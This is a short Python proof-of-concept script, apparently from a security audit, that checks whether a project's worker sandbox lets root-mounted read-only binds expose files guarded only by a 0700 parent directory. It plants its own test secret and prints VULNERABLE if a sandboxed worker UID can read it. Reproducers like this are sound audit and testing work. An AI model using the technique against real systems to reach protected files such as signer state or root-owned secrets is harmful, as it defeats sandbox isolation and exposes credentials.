"""H4: sandbox-mode ro_binds are mounted by root, so a caller can expose to the leased worker UID a file whose
own mode is world-readable but which is protected only by a 0700 parent directory (e.g. under /root or a
signer state dir). Run as root: python3 -I h4_bind_parent_dac_bypass.py <repo>"""
import json, os, secrets, shutil, subprocess, sys
repo = sys.argv[1]; py = sys.executable
W = os.path.dirname(os.path.abspath(__file__)); priv = os.path.join(W, "h4_private")
shutil.rmtree(priv, ignore_errors=True); os.makedirs(priv); os.chmod(priv, 0o700)
with open(os.path.join(priv, "secret.txt"), "w") as fh: fh.write("H4-SECRET-BEHIND-0700-DIR\n")
os.chmod(os.path.join(priv, "secret.txt"), 0o644)
direct = subprocess.run(["setpriv", "--reuid=65534", "--regid=65534", "--clear-groups", "cat", os.path.join(priv, "secret.txt")],
                        capture_output=True, text=True)
tok = secrets.token_hex(16)
uid = json.loads(subprocess.run([py, "-I", f"{repo}/core/run_isolation.py", "--lease", "1", tok], capture_output=True, text=True).stdout)[0]
assert subprocess.run([py, "-I", f"{repo}/core/run_isolation.py", "--consume", str(uid), tok]).returncode == 0
sys.path.insert(0, f"{repo}/core"); import worker_sandbox as ws
cfg = ws.build_config(run_token=secrets.token_hex(8), uid=uid, stage_dir="/tmp", binds=[[os.path.join(priv, "secret.txt"), "/s"]],
                      argv_tail=["-c", "import os; print(os.getuid(), open('/s').read().strip())"], timeout=10, lease_token=tok)
p = subprocess.run([py, "-I", f"{repo}/core/sandbox_supervisor.py", json.dumps(cfg)], capture_output=True, text=True)
shutil.rmtree(priv)
print("direct read as 65534 rc:", direct.returncode, direct.stderr.strip()[:80])
print("sandbox worker stdout:", p.stdout.strip()); print("status ok:", json.loads(p.stderr.strip().splitlines()[-1]).get("ok"))
v = "H4-SECRET" in p.stdout; print("VULNERABLE" if v else "NOT-REPRODUCED"); sys.exit(1 if v else 0)
